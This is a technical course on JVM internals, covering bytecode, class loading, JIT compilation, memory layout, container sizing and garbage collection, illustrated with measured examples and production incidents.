# Java and the JVM From the Inside
> What happens between your source code and the CPU: class loading, JIT, memory, garbage collection, collections, threads, Spring and JPA, with the failures you meet in production.
@@lesson From source to a running class
A Java program is compiled twice. `javac` turns source into **bytecode**, instructions for an imaginary machine. The **JVM** (Java Virtual Machine) then runs that bytecode on a real CPU, and compiles the busy parts to machine code while the program runs. This is why the same `.jar` runs on Windows, Linux and ARM, and also why a Java service is slow in its first minute.

```flow
Price.java > javac > Price.class (bytecode) > class loader > interpreter > JIT compiler > machine code
```

| Name | What it is |
|---|---|
| JVM | The program that loads and runs bytecode. The common one is **HotSpot**, part of OpenJDK |
| JRE | JVM plus the standard library. Since Java 11, Oracle no longer ships it as a separate download |
| JDK | All of that plus tools: `javac`, `javap`, `jcmd`, `jlink` |
| LTS | A release with long support. The LTS releases are **8, 11, 17, 21 and 25**. A new feature release comes every six months. Java 27 (September 2026) is the newest, and the next planned LTS is Java 29 |

These notes describe HotSpot on 64-bit machines and use Java 25 as the base. Where another version behaves differently, the text says so. The plain Java programs were compiled and run with JDK 25. The snippets that need Spring, JPA, JUnit, Mockito or Testcontainers were not compiled or run here, only checked against the documentation.

## What javac does, and what it does not
`javac` parses the source, checks types, removes syntax sugar (lambdas, enhanced `for`, autoboxing, generics) and writes one `.class` file per class. It does almost **no optimisation**. Only constants are folded: `60 * 60 * 24` becomes `86400`. All serious optimisation is left to the JIT, because only the JIT knows how the program really behaves.

A class file has a fixed order:

```fields
0xCAFEBABE:3, version:2, constant pool:5, flags and names:3, fields:2, methods with bytecode:5, attributes:2
```

- **Version**: 52 is Java 8, 55 is 11, 61 is 17, 65 is 21, 69 is 25. Running a newer file on an older JVM gives `UnsupportedClassVersionError`.
- **Constant pool**: a table of all names, types and literals. Bytecode refers to entries by number, such as `#7`. References to other classes are stored **by name**. They become real pointers only at run time.

## javap: read bytecode line by line
The JVM is a **stack machine**. An instruction takes its inputs from a small operand stack and puts its result back there. Parameters and local variables live in numbered slots.

```java
public class Price {
    static int total(int unit, int qty) {
        int sum = unit * qty;
        return sum > 1000 ? sum - 100 : sum;
    }
}
```

`javap -c -v Price` prints this for the method (javac and javap of JDK 25, line tables removed):

```
static int total(int, int);
  descriptor: (II)I
  Code:
    stack=2, locals=3, args_size=2
       0: iload_0
       1: iload_1
       2: imul
       3: istore_2
       4: iload_2
       5: sipush        1000
       8: if_icmple     18
      11: iload_2
      12: bipush        100
      14: isub
      15: goto          19
      18: iload_2
      19: ireturn
```

| Line | Meaning | Stack for `total(300, 4)` |
|---|---|---|
| `(II)I` | Takes two `int`, returns `int` | |
| `stack=2, locals=3` | Needs at most 2 stack cells and 3 slots: `unit`, `qty`, `sum` | empty |
| 0, 1 | Push slot 0 and slot 1 | 300, 4 |
| 2 | Pop both, push the product | 1200 |
| 3 | Pop into slot 2, which is `sum` | empty |
| 4, 5 | Push `sum` and the constant | 1200, 1000 |
| 8 | Pop both. If 1200 <= 1000, jump to 18. It is not, so go on | empty |
| 11, 12, 14 | Push `sum`, push 100, subtract | 1100 |
| 15 | Jump to 19 | 1100 |
| 19 | Return the top of the stack | returns 1100 |

The numbers on the left are byte positions, so they jump by the size of each instruction. You read bytecode to answer questions such as "is this boxed?" (look for `Integer.valueOf`) or "which overload was chosen?". `javap -c` is enough for that.

Five instructions call methods, and interviewers like them:

| Instruction | Used for |
|---|---|
| `invokestatic` | Static methods |
| `invokespecial` | Constructors and `super` calls |
| `invokevirtual` | Normal methods. The target depends on the real class of the object |
| `invokeinterface` | The same, through an interface |
| `invokedynamic` | Lambdas, and string `+` since Java 9. The target is linked at the first run |

## Class loading: three phases, on first use
The JVM does not load all classes at the start. A class is loaded when something first needs it.

```tree
Class is needed for the first time
  1. Loading | Find the bytes, parse them, create the Class object
  2. Linking
    Verification | Is the bytecode well formed and type safe? Protects the JVM
    Preparation | Give static fields memory and default values: 0, false, null
    Resolution | Turn names in the constant pool into direct pointers, usually lazily
  3. Initialisation | Run static assignments and static blocks from top to bottom, once
```

**Initialisation** starts when code creates an instance, calls a static method, reads a static field that is not a compile-time constant, or initialises a subclass. The JVM holds a lock per class while this runs. So a static initialiser runs exactly once, even with many threads. The "static holder" singleton relies on this.

### Who loads what: delegation
A **class loader** is an object that finds class bytes. There are three built-in ones, and each asks its parent first:

```seq
Your code -> App loader: load java.util.List
App loader -> Platform loader: ask the parent first
Platform loader -> Bootstrap loader: ask the parent first
Bootstrap loader --> App loader: found in java.base
note: For com.shop.Cart both parents answer no
App loader -> App loader disk: read it from the class path
```

Delegation means that nobody can replace `java.lang.String` with their own version. Application servers and plugin systems change the order on purpose, so each web app can use its own library version.

**A class is identified by its name plus its loader.** The same class file loaded by two loaders gives two different types. That is the strange error `Cart cannot be cast to Cart`.

### When it goes wrong
| Error | Cause |
|---|---|
| `ClassNotFoundException` | Code asked for a class **by name** (`Class.forName`, a JDBC driver) and it is not on the class path |
| `NoClassDefFoundError` | The class was there at compile time and is missing now, or its static initialiser failed earlier |
| `ExceptionInInitializerError` | A static block threw. This is the **first** error, and the one with the real cause. Later uses only say `NoClassDefFoundError` |
| `NoSuchMethodError` | Two versions of a library. You compiled against one, and the other is on the class path |

For the last one, run `mvn dependency:tree` or `gradle dependencies` and look for two versions of the same library.

## Starting faster: do the work before
A Spring service may load ten to twenty thousand classes at the start. Parsing and verifying them each time is waste.

| Technique | Since | What is saved | Cost |
|---|---|---|---|
| Default CDS archive | 12 | JDK classes come parsed from a shared, mapped file | None, on by default |
| Application CDS | 10 | The same for your classes | One training run |
| **AOT cache** (Project Leyden) | 24, simpler flags and method profiles in 25 | Classes already loaded and linked, plus profiles for the JIT | A training run. Same JDK version, OS and CPU type, and the same class path |
| **GraalVM Native Image** | Separate product | Everything compiled to an executable before the start. No JIT, no warm-up | Long build. "Closed world": reflection, proxies and dynamic loading must be declared. Peak speed can be lower |

```bash
# Java 25: one training run writes the cache, later runs use it
java -XX:AOTCacheOutput=app.aot -cp app.jar com.shop.Main
java -XX:AOTCache=app.aot       -cp app.jar com.shop.Main
```

Measured here with JDK 25 on a Windows laptop: a small program using an HTTP client, streams and regular expressions loads about 2,250 classes. Median of nine starts:

```bars
All class sharing off: 1094 ms
Default (CDS archive of the JDK): 854 ms
With an AOT cache: 714 ms
```

The machine was busy with other work, so read the order and not the exact values. The gain grows with the number of classes, as the story at the end shows.

**For system design:** start time decides how fast you can scale out. If a pod needs 40 seconds until it is ready, autoscaling cannot catch a peak that arrives in 10 seconds. You need spare capacity, a scheduled scale-up, or a faster start. Native images fit short-lived work, such as serverless functions and command-line tools. A long-running service gains more from the JIT.

**Python** also compiles to bytecode for a stack machine, but standard CPython mostly interprets it. **C and C++** compile straight to machine code for one platform and link before the start. A missing symbol there fails at build or program start, while in Java `NoSuchMethodError` can appear after weeks, when a rare path runs first.

```real
Where: A shop runs 60 Spring services in Kubernetes. Each release restarts all pods, so class loading happens hundreds of times a day.
Problem: After a library upgrade, the service started and passed the health check. Two days later the refund path failed with `NoSuchMethodError`. Two libraries needed different versions of a JSON library, and the build silently chose the older one. Classes are linked on first use, so nobody saw it at the start.
Fix: Let the build fail when versions conflict (the Maven Enforcer rule `dependencyConvergence`, or `failOnVersionConflict` in Gradle). Test rare paths as well.
Problem: Logs were full of `NoClassDefFoundError: Could not initialize class PriceRules`, and the jar clearly contained the class. The real cause was one line hours earlier: a static block read a configuration file that did not exist.
Fix: Search the log for the first `ExceptionInInitializerError`. Then move file and network access out of static blocks and into a normal object that can fail with a clear message.
Story: The OpenJDK team measured Spring PetClinic, which loads about 21,000 classes at startup. It started in 4.486 seconds on JDK 23 and in 2.604 seconds on JDK 24 with an AOT cache, which is 42% less. The cache file took 130 MB. | https://openjdk.org/jeps/483
```

@@lesson The JIT compiler and warm-up
The JVM starts every method in the **interpreter**, which reads bytecode one instruction at a time. That starts at once but runs slowly: 10 to 100 times slower than compiled code is normal, and more in tight loops. The **JIT** (just-in-time) compiler watches which methods are busy and turns only those into machine code. The name HotSpot comes from this idea: a small part of the code uses most of the time.

## Two compilers, five levels
| Level | Who | Speed of the result | Why it exists |
|---|---|---|---|
| 0 | Interpreter | Slowest | Starts immediately, counts calls and loops |
| 1 | C1, no counting | Good | Trivial methods such as getters. Nothing more to gain |
| 2 | C1, light counting | Good | Used for a while when C2 is overloaded |
| 3 | C1, full profiling | About 30% slower than level 2 | Quick code that **collects facts** for C2 |
| 4 | C2 | Best | Slow to compile, uses the facts to optimise hard |

**C1** compiles fast and optimises a little. **C2** compiles slowly and optimises a lot. A normal hot method goes 0, 3, 4:

```graph
node Interpreter 0 0
node C1 with profiling 1 0
node C2 optimised 1 1
Interpreter -> C1 with profiling: about 200 calls
C1 with profiling -> C2 optimised: about 5,000 calls
C2 optimised --> Interpreter: an assumption broke
```

These are the default limits in the JDK 25 source. The JVM raises them when the compile queue is long.

| Step | Compile when |
|---|---|
| 0 to 3 | More than 200 calls, or more than 100 calls and calls + loop turns above 2,000 |
| 3 to 4 | More than 5,000 calls, or more than 600 calls and calls + loop turns above 15,000 |
| A loop inside one long call | More than 60,000 turns (level 3) or 40,000 turns (level 4) |

The last row is **on-stack replacement** (OSR). `main` may be called once and loop for an hour. The JVM swaps the running frame to compiled code in the middle of the loop.

Compilation runs on background threads. Until it is finished, the old version keeps running, so no request waits for a compiler. But the compiler threads use CPU, and at the start of a small container they compete with your requests.

```timeline
unit s
Interpreter: 0-6 most requests; 6-20 rare paths only
C1 code: 2-14 hot methods, with counters
C2 code: 8-40 the hottest methods
Compiler threads: 1-16! use a lot of CPU; 16-40 quiet
```

The time values are an example. A real service needs from seconds to minutes. On a small scale you can see it in any program. This is one method that sums 1,000 numbers through an interface call, measured in rounds of 200 calls (JDK 25, laptop):

```bars
log
Round 1: 139,655 ns per call
Round 2: 32,872 ns per call
Round 3: 9,165 ns per call
Round 4 and later: 776 ns per call
Interpreter only (-Xint): 170,216 ns per call
```

The code did not change. Compiled by C2, this loop is about 200 times faster than in the interpreter.

## What C2 does with the facts
### Inlining: the most important one
**Inlining** copies the body of a called method into the caller. The call itself is cheap. The real gain is that the compiler now sees both pieces together and can simplify them.

Default limits: a method of up to **35 bytes of bytecode** is inlined if it was called at all. A *hot* method may be up to 325 bytes on common 64-bit platforms. Nesting stops at 15 levels. Small methods are therefore not slow. One huge method of 2,000 bytes is worse, because it is never inlined.

An interface call has several possible targets, so C2 looks at the profile of this one call:

| Seen at this call | Name | Result |
|---|---|---|
| 1 class | Monomorphic | Check the class, then inlined body |
| 2 classes | Bimorphic | Two checks, both bodies inlined |
| 3 or more | Megamorphic | A real table lookup, usually no inlining |

### Escape analysis: the object that never exists
C2 asks: can anyone outside this method see this object? If not, the object does not **escape**.

```java
import com.sun.management.ThreadMXBean;
import java.lang.management.ManagementFactory;

public class Escape {
    record Money(long cents) {
        Money plus(Money other) { return new Money(cents + other.cents); }
    }

    static long withTax(long[] cents) {             // the object dies inside one turn
        long total = 0;
        for (long c : cents) {
            total += new Money(c).plus(new Money(c / 5)).cents();
        }
        return total;
    }

    static long running(long[] cents) {             // the object lives across turns
        Money sum = new Money(0);
        for (long c : cents) {
            sum = sum.plus(new Money(c));
        }
        return sum.cents();
    }

    public static void main(String[] args) {
        long[] cents = new long[1000];
        java.util.Arrays.fill(cents, 499);
        long sink = 0;
        for (int i = 0; i < 30_000; i++) sink += withTax(cents) + running(cents);   // warm up

        var threads = (ThreadMXBean) ManagementFactory.getThreadMXBean();
        long id = Thread.currentThread().threadId();
        long a = threads.getThreadAllocatedBytes(id);
        for (int i = 0; i < 1000; i++) sink += withTax(cents);
        long b = threads.getThreadAllocatedBytes(id);
        for (int i = 0; i < 1000; i++) sink += running(cents);
        long c = threads.getThreadAllocatedBytes(id);
        System.out.println("withTax: " + (b - a) / 1000 + " bytes per call");
        System.out.println("running: " + (c - b) / 1000 + " bytes per call");
        if (sink == 42) System.out.println(sink);   // keep the results alive
    }
}
```

Output on JDK 25, first normally and then with `-XX:-DoEscapeAnalysis`:

```
withTax: 0 bytes per call          withTax: 72000 bytes per call
running: 24024 bytes per call      running: 48024 bytes per call
```

- `withTax` makes three `Money` objects per item, 24 bytes each, so 72,000 bytes for 1,000 items. C2 inlines everything, sees that nothing escapes, and keeps only the `long` values in registers. **Zero** allocation. This is **scalar replacement**.
- In `running`, `sum` is a different object in each turn of the loop. C2 cannot merge them into one set of registers here, so 1,001 objects remain. Only the short-lived `new Money(c)` disappears.

The lesson: small temporary objects are usually free, but this is an optimisation and not a promise. Measure the allocation rate instead of guessing. Escape analysis can also remove a lock on an object that no other thread can see.

### Speculation, and paying for it: deoptimisation
C2 bets on the profile. "This `if` was never true." "This field was never null." "Only one class implements this interface." It compiles the fast path only and leaves a trap for the rest.

1. The trap fires, for example because a second implementation appears.
2. The JVM rebuilds the interpreter frame with the same local variables at the same position.
3. The method continues in the interpreter. The result is correct, only slower.
4. The compiled code is marked **not entrant**: no new call may use it.
5. New counts are collected, and the method is compiled again without the wrong assumption.

`-XX:+PrintCompilation` shows this. In this run (JDK 25), `total` was called 20,000 times with discount class A and then with class B. The columns are ms since start, compile number, level, method and bytecode size. Lines for on-stack replacement are left out:

```
403   40       3       Warm::total (46 bytes)
415   43       4       Warm::total (46 bytes)
424   40       3       Warm::total (46 bytes)   made not entrant: not used
456   43       4       Warm::total (46 bytes)   made not entrant: uncommon trap
457   47       4       Warm::total (46 bytes)
```

Lines 1 and 2 are normal progress: C1, then C2 after 12 ms. Line 3 retires the C1 version. Line 4 is the deoptimisation: class B appeared, the assumption "always class A" was wrong, and the trap fired. Line 5 is the new C2 version, which knows both classes.

## The code cache
Compiled code lives outside the heap in the **code cache**, 240 MB by default (`-XX:ReservedCodeCacheSize`). When it is full, the JVM first removes cold code. If that is not enough, it logs `CodeCache is full. Compiler has been disabled.` New hot methods then stay slow until space is free. Check with `jcmd <pid> Compiler.codecache`.

## Measuring correctly
A loop with `System.nanoTime()` around it lies. The first turns are interpreted, and C2 may delete a calculation whose result nobody uses. Use **JMH**, the OpenJDK benchmark tool. It warms up first, uses separate JVMs and consumes results so they are not removed.

## What it changes in a design
- **Rolling deployment:** a new pod must not get its full share of traffic in the first second. Use a readiness check that passes after warm-up requests, and "slow start" in the load balancer.
- **Autoscaling on CPU:** compile threads push the CPU of a new pod up. The autoscaler sees high CPU and adds more new pods. Give a start-up delay for metrics.
- **CPU limits:** a limit of half a core makes warm-up several times longer. More CPU at the start is often worth more than more pods.
- **Java 25** can store method profiles in the AOT cache (JEP 515). The JIT then knows the hot methods from the training run and compiles them at once.

**C and C++** have no warm-up and always the same speed, but the compiler must guess what is hot unless you do profile-guided builds. **Python** 3.13 and later contain an experimental JIT that is off by default in normal builds, so hot code usually moves to C libraries such as NumPy.

```real
Where: The payment API of a food app, 12 pods, 1 CPU each. Median 8 ms when warm. Deployments happen at noon, before the lunch peak.
Problem: For about 90 seconds after each release the p99 (the time that 99% of the requests stay under) rose from 40 ms to 1.8 s, and some calls ran into the 2 s timeout. Each new pod got one twelfth of the traffic while its code was still interpreted and the compiler threads used most of its only CPU.
Fix: Send a few hundred realistic requests to the pod itself before the readiness probe says yes. Replace one pod at a time, and let the balancer increase its share over a minute. Allow a higher CPU limit during the start.
Problem: A hot method became slower on one day of the week, with no release. On that day, a third discount type was active, so the call in the central loop had three possible classes and was not inlined any more.
Fix: Confirm it with a profiler (async-profiler shows `itable stub` or `vtable stub`), then move the decision out of the inner loop: pick the discount once per order, not once per item.
```

@@lesson Memory areas, object layout and the container
A Java process uses much more memory than its heap. If you know the areas, you can say why a pod with a 1 GB limit dies although `-Xmx` is 768 MB, and why one million `Long` values cost 88 MB in a map instead of 16.

## The areas
| Area | Holds | One per | Default limit | When it is full |
|---|---|---|---|---|
| **Heap** | All objects and arrays | JVM | 1/4 of the memory the JVM sees | `OutOfMemoryError: Java heap space` |
| **Thread stack** | One frame per method call: local variables, operand stack, return address | Platform thread | Usually 1 MB reserved on 64-bit Linux | `StackOverflowError` |
| **Metaspace** | Class descriptions, methods, constant pools | JVM, split by class loader | No limit | `OutOfMemoryError: Metaspace` if you set a limit, otherwise the process grows |
| **Code cache** | Machine code from the JIT | JVM | 240 MB | The compiler pauses, code stays slow |
| **Direct memory** | `ByteBuffer.allocateDirect`, used by Netty, Kafka and NIO | JVM | Same as the maximum heap | `OutOfMemoryError: Cannot reserve ... direct buffer memory` |
| **JVM internals** | GC tables, compiler work space, symbols | JVM | None | The process grows |

Local variables hold either a primitive value or a **reference**. The object itself is always in the heap, unless the JIT removed it (see escape analysis in the lesson before).

```java
import java.util.ArrayList;
import java.util.List;

public class Areas {
    static final List<String> CART = new ArrayList<>();   // reference in the Class object, list in the heap

    static int add(String item, int qty) {                // item: a reference in this frame. qty: a value in this frame
        String line = item + " x" + qty;                  // the new String is in the heap
        CART.add(line);
        return CART.size();                               // the frame is removed here. The String stays alive through CART
    }

    public static void main(String[] args) {
        System.out.println(add("tea", 2));
    }
}
```

```cells
Stack of main, frame of add: item = ref, qty = 2, line = ref
Heap: String tea, *String tea x2, ArrayList, Object array of the list
Metaspace: class Areas, class ArrayList, class String
```

`StackOverflowError` almost always means recursion that never ends, or recursion over data that is too deep, such as a linked structure with 100,000 elements. Raise `-Xss` only for a known depth. Better, use a loop with your own `ArrayDeque`.

## What one object costs
Each object starts with a **header**, and its size is rounded up to a multiple of 8 bytes.

| Part | Classic layout | Compact headers |
|---|---|---|
| **Mark word** | 8 bytes: identity hash code, GC age, lock state | 8 bytes in total. The class pointer shrinks to 22 bits and moves into the mark word |
| **Class pointer** | 4 bytes (compressed) | inside the mark word |
| Array length, arrays only | 4 bytes | 4 bytes |

Compact headers in 64 bits:

```fields
class pointer:22, identity hash:31, reserved:4, GC age:4, self:2, lock:2
```

Precisely, these are 22 + 31 + 4 + 4 + 1 + 2 = 64 bits. Four age bits mean a maximum age of 15, which you meet again in the next lesson.

| Java version | Compact headers |
|---|---|
| Up to 23 | Not available in OpenJDK |
| 24 | Experimental |
| 25 | Supported, switch on with `-XX:+UseCompactObjectHeaders` |
| 27 | On by default |

Fields come after the header. The JVM **reorders** them, so an `int` can fill the 4-byte gap before a `long`. You do not need to sort fields yourself. Now by hand, for `Point(int x, int y)`:

```
classic: 12 header + 4 x + 4 y = 20, rounded up to 24
compact:  8 header + 4 x + 4 y = 16
```

This program measures it, by dividing the bytes allocated by the number of objects:

```java
import com.sun.management.ThreadMXBean;
import java.lang.management.ManagementFactory;
import java.util.function.IntFunction;

public class Sizes {
    record Point(int x, int y) {}

    static final int N = 100_000;
    static final ThreadMXBean THREADS = (ThreadMXBean) ManagementFactory.getThreadMXBean();
    static final Object[] keep = new Object[N];

    static void size(String name, IntFunction<Object> make) {
        long id = Thread.currentThread().threadId();
        for (int i = 0; i < N; i++) keep[i] = make.apply(i);     // load all classes first
        long before = THREADS.getThreadAllocatedBytes(id);
        for (int i = 0; i < N; i++) keep[i] = make.apply(i);
        long used = THREADS.getThreadAllocatedBytes(id) - before;
        System.out.println(name + " " + Math.round(used / (double) N));
    }

    public static void main(String[] args) {
        size("Object", i -> new Object());
        size("Integer", i -> Integer.valueOf(1000 + i));
        size("Long", i -> Long.valueOf(1000L + i));
        size("Point", i -> new Point(i, i));
        size("byte[5]", i -> new byte[5]);
    }
}
```

| Object, measured on JDK 25 | Classic | Compact |
|---|---|---|
| `Object` | 16 | 8 |
| `Integer` | 16 | 16 (8 + 4 = 12, rounded up) |
| `Long` | 24 | 16 |
| `Point` | 24 | 16 |
| `byte[5]` | 24 | 24 |
| `HashMap<Long, Long>` with 1 million entries | 88 MB | 64 MB |

The last row by hand, classic: a map node is 32 bytes (12 header, 4 hash, three references of 4, rounded up), and two `Long` objects are 48. That is 80 MB for a million entries. The table has 2,097,152 slots of 4 bytes, which is 8.4 MB. Together 88 MB, for 16 MB of real numbers.

```bars
Two long arrays: 16 MB
HashMap with compact headers: 64 MB
HashMap with classic headers: 88 MB
```

### Compressed references and the 32 GB cliff
A 64-bit address needs 8 bytes. Because every object starts at a multiple of 8, the JVM stores the address divided by 8 in 4 bytes. That reaches 2^32 × 8 = **32 GB**. With a larger heap, references need 8 bytes again and all objects grow. A 34 GB heap can hold *less* than a 31 GB heap. So stay below about 31 GB, or go far above it, or run two processes. ZGC always uses 8-byte references.

## Why the process is bigger than the heap
The operating system sees **RSS** (resident set size): all pages the process really touched. **Native Memory Tracking** shows the parts. A test program on JDK 25 with `-Xmx512m`, 200 waiting threads and one 64 MB direct buffer:

```bash
java -XX:NativeMemoryTracking=summary -Xmx512m -jar app.jar
jcmd <pid> VM.native_memory summary
```

```
Total: reserved=2268058KB, committed=427482KB
-   Java Heap (reserved=524288KB,  committed=261120KB)
-      Thread (reserved=231147KB,  committed=14719KB)
-        Code (reserved=247970KB,  committed=7646KB)
-          GC (reserved=64460KB,   committed=59324KB)
-       Other (reserved=65536KB,   committed=65536KB)
-   Metaspace (reserved=65548KB,   committed=716KB)
```

- **Reserved** is address space, and costs nothing. **Committed** is what the JVM may use now. Watch this one.
- Thread: over 200 stacks reserve 1 MB each, but only about 14 MB is committed. "1 MB per thread" is a limit, not the usual use.
- GC: the tables of G1 take 59 MB for this 512 MB heap on a 12-core machine. Serial needs far less.
- Other: exactly the 64 MB direct buffer. It is **not** in the heap and `-Xmx` does not limit it.

## In a container
The kernel limits the whole process, not the heap. (How cgroups do that is in the topic Docker and Containers.) What is special about Java:

1. Since Java 10, and in later Java 8 updates, the JVM reads the container limits. The default heap is **1/4 of the container limit**. A 1 GB pod gets a 256 MB heap, and most of what you pay for is unused.
2. So set it: `-XX:MaxRAMPercentage=60`, or a fixed `-Xmx`.
3. Leave room for everything else. An example service with a 1,024 MB limit:

| Part | At 75% heap | At 60% heap |
|---|---|---|
| Heap | 768 | 614 |
| Metaspace | 120 | 120 |
| Code cache | 60 | 60 |
| Direct buffers | 64 | 64 |
| GC and other JVM memory | 30 | 30 |
| Stacks really used | 20 | 20 |
| **Total MB** | **1,062: killed** | **908: fits** |

The kernel sends `SIGKILL`. There is no exception, no heap dump and no log line. You see exit code **137** (128 + 9) and `OOMKilled` in `kubectl describe pod`. This is a different problem from a Java `OutOfMemoryError`:

| | `OutOfMemoryError` | OOMKilled |
|---|---|---|
| Who decides | The JVM: heap (or another area) is full | The kernel: the whole process is over the limit |
| Evidence | Stack trace, heap dump | Exit code 137, nothing in the app log |
| First step | Heap dump, look for a leak | Native memory summary. Often the heap was set too **large** |

The JVM also derives thread counts from the CPU limit: GC threads, compiler threads and the common pool. With less than 2 CPUs or less than 1,792 MB, Java up to 26 silently picks the **Serial** collector. From Java 27 it picks G1 everywhere (JEP 523). Check with `java -Xlog:gc -version` inside the container.

**For system design:** estimate the memory per instance from objects, not from raw data. A rule for a plan: Java objects in a map take 3 to 6 times the size of their numbers. Ten million `Long` pairs are 160 MB of data and nearly 900 MB of heap, which decides whether the data fits in the service or belongs in Redis.

**Python** objects are larger still: a small `int` takes 28 bytes. **C and C++** have no header for a plain struct (8 bytes for this `Point`), and an array of structs lies in one block. In Java an array of `Point` holds references. Value classes, which can remove this layer, are a preview in Java 28 (JEP 401).

```real
Where: A pricing service keeps all current offers in memory, so an answer needs no database call. 6 pods with a 2 GB limit each.
Problem: Pods restarted a few times a day with exit code 137. The heap graph looked healthy, never above 70%. The team raised `-Xmx` from 1.4 GB to 1.7 GB, and the restarts became more frequent.
Fix: The process was over the limit, not the heap. Native Memory Tracking showed direct buffers of the HTTP client growing to 400 MB. Set the heap back to 60%, set `-XX:MaxDirectMemorySize`, and alert on the memory of the container next to the memory of the heap.
Problem: A map from product ID to price with 20 million entries needed 1.7 GB of heap, although the numbers are only 320 MB.
Fix: Use two sorted `long` arrays with binary search, or a map library for primitive types such as Eclipse Collections. The same data then needs well under 700 MB, and the garbage collector has a few large arrays to follow instead of 60 million objects.
Story: Amazon runs hundreds of services in production with compact object headers, most of them with a version brought back to Java 17 and 21. In one test, the SPECjbb2015 benchmark needed 22% less heap space and 8% less CPU time. | https://openjdk.org/jeps/534
```

@@lesson Garbage collection: what happens step by step
You write `new`, and never `free`. The **garbage collector** (GC) finds objects that the program can no longer reach and reuses their memory. This removes whole classes of C bugs (use after free, double free). The price is CPU time, extra memory and moments when your threads must stop.

## Reachable or garbage?
The GC does not count references. It starts at the **roots** and follows every reference.

| GC root | Example |
|---|---|
| Local variables and parameters in every live thread's stack | `order` in a running method |
| Static fields of loaded classes | `static final Map CACHE` |
| Live threads themselves, with their `ThreadLocal` values | A worker of a pool |
| References held by native code (JNI) and by the JVM | A class loader in use |

```graph
node Stack of thread 1 0 0
node Static CACHE 0 1
node Order 1 0
node Customer 2 0
node Map 1 1
node Old order A 1 2 bad
node Old order B 2 2 bad
Stack of thread 1 -> Order
Order -> Customer
Static CACHE -> Map
Old order A -> Old order B
Old order B -> Old order A
```

A and B point at each other, but no root leads to them. They are garbage. So cycles are no problem in Java. **CPython** counts references and needs an extra collector for cycles. In **C++**, two `shared_ptr` in a cycle leak.

## Three ways to get the memory back
| Method | How | Good | Bad |
|---|---|---|---|
| Mark and sweep | Mark live objects, put the gaps on a free list | Nothing moves | **Fragmentation**: free memory in small pieces |
| Mark and compact | Mark, then slide live objects together | No gaps | Several passes, references must be updated |
| **Copying** | Copy live objects to an empty area, forget the old area | Cost depends only on the **live** objects. No gaps | Needs an empty area |

Remember the bold cell. With 500 MB in use and 5 MB alive, a copying collector does the work for 5 MB. Garbage costs nothing.

## The generational idea
Most objects die young: request objects, strings, iterators. A few live long: caches, pools, Spring beans. So the heap is split:

```fields
Eden (new objects):8, S0:1.2, S1:1.2, Old generation (survivors of many collections):14
```

The two **survivor** spaces S0 and S1 change roles. One of them is always empty. The young part is collected often and quickly by copying. The old part is collected rarely.

## Allocation: a few instructions
Every thread owns a private piece of Eden, the **TLAB** (thread-local allocation buffer). `new` then means: take the current pointer, add the size, check the end.

1. **Fast path:** it fits in the TLAB. Move the pointer, write the header, done. No lock.
2. **TLAB is full:** the thread takes a new one from Eden. A big object that would waste too much goes directly into Eden or, for G1, into its own regions.
3. **Eden is full:** a **minor GC** (young collection) starts.
4. **Even then no space:** a full collection.
5. **Still no space:** `OutOfMemoryError: Java heap space`.

```cells
TLAB of thread 1: used, used, used, *free from here, free, free
TLAB of thread 2: used, *free from here, free, free, free, free
```

So allocation in Java is often cheaper than `malloc`. The cost comes later, for objects that survive.

## A minor GC, traced
To stay small: Eden holds 6 objects, and objects move to the old generation at age 2.

| Step | Eden | S0 | S1 | Old |
|---|---|---|---|---|
| Six new objects | A B C D E F | | | |
| **GC 1.** Roots reach only B and E | empty | B1 E1 | | |
| Six more | G H I J K L | B1 E1 | | |
| **GC 2.** Alive: B, H, K. E is dead now | empty | empty | B2 H1 K1 | |
| Six more | M N O P Q R | | B2 H1 K1 | |
| **GC 3.** Alive: B, H, Q. B reached age 2 | empty | H2 Q1 | empty | **B** |

What the JVM does inside each GC:

1. Eden is full. The JVM asks all threads to stop at a **safepoint**.
2. GC threads scan the roots, plus the **dirty cards** of the old generation (next section).
3. Each young object they reach is copied: to the empty survivor space with age + 1, or to the old generation if it is old enough or the survivor space is full.
4. The old copy gets a **forwarding pointer**. If another reference leads to the same object, it finds the new address there and the object is not copied twice.
5. All references are updated. Eden and the used survivor space are now empty as a whole.
6. The threads continue.

Now try it. In this model Eden holds 9 objects, a survivor space holds 4, and objects move to the old generation after 3 collections.

1. Press Allocate three times. Eden is full. Press Drop some references, then Minor GC. Compare "Copied objects" with the number that died.
2. Repeat this three times and watch the ages, and the two survivor spaces changing roles.
3. Press Reset, allocate nine objects and run Minor GC without dropping anything. Four fit in the survivor space, and five go to the old generation too early.
4. Drop references again and use Full GC. It is the only button that removes dead objects from the old generation, and its pause is much longer.

```viz gc
```

The real default limit is age 15. But the JVM lowers it by itself when survivors fill more than half of a survivor space.

### The same in a real log
A program allocates 1 KB arrays and keeps every tenth one until 40,000 newer ones exist, so about 40 MB is alive. JDK 25, Serial collector, 512 MB heap:

```
GC(5) Desired survivor size 8945664 bytes, new threshold 1 (max threshold 15)
GC(5) - age   1:   14305200 bytes,   14305200 total
GC(5) DefNew: 153745K->13969K(157248K) Eden: 139776K->0K From: 13969K->13969K
GC(5) Tenured: 56723K(349568K)->70693K(349568K)
GC(5) Pause Young (Allocation Failure) 205M->82M(494M) 17.219ms
```

- Eden held 137 MB. Only about 14 MB survived. The pause paid for about 28 MB of copying (new survivors and promoted ones), not for 137.
- 14.3 MB survive, but the JVM wants at most 8.9 MB in the survivor space. So it sets the threshold to **1**: whatever survives once more is promoted.
- The old generation (`Tenured`) grows by 14 MB at each GC, 56,723 to 70,693 KB, although the program keeps only 40 MB alive. The promoted arrays die in the old generation. This is **premature promotion**.
- After 21 collections, the heap held 287 MB after GC, and 40 MB of it was alive.

The cure is a larger young generation, so objects have time to die, or a shorter life for the objects.

## Card table and write barrier
A minor GC must not scan the old generation, that would be slow. But an old object may point to a young one. Example: an old `HashMap` gets a new entry. If the GC missed that, it would delete a live object.

So each reference store runs a few extra instructions, the **write barrier**. It marks where the write happened in the **card table**: one byte for each 512 bytes of heap.

```cells
Old generation, 512-byte cards: card 0, card 1, *card 2 holds a reference to a young object, card 3
Card table: clean, clean, *dirty, clean
```

The minor GC scans only dirty cards. One byte per 512 is 0.2% of the heap. This is also why writing references costs more than writing an `int`, and why a huge old map with many updates makes young collections slower.

## Safepoints: how all threads stop
A thread can stop only where the JVM knows all its references: at a **safepoint**. Compiled code checks a flag at method returns and loop ends. When the JVM wants a pause:

```timeline
unit ms
Thread 1: 0-3 runs; 3-4 stops at its next check; 6-18! waits; 18-24 runs
Thread 2: 0-6 in a long copy, no check; 6-18! waits; 18-24 runs
GC: 6-18 collects
```

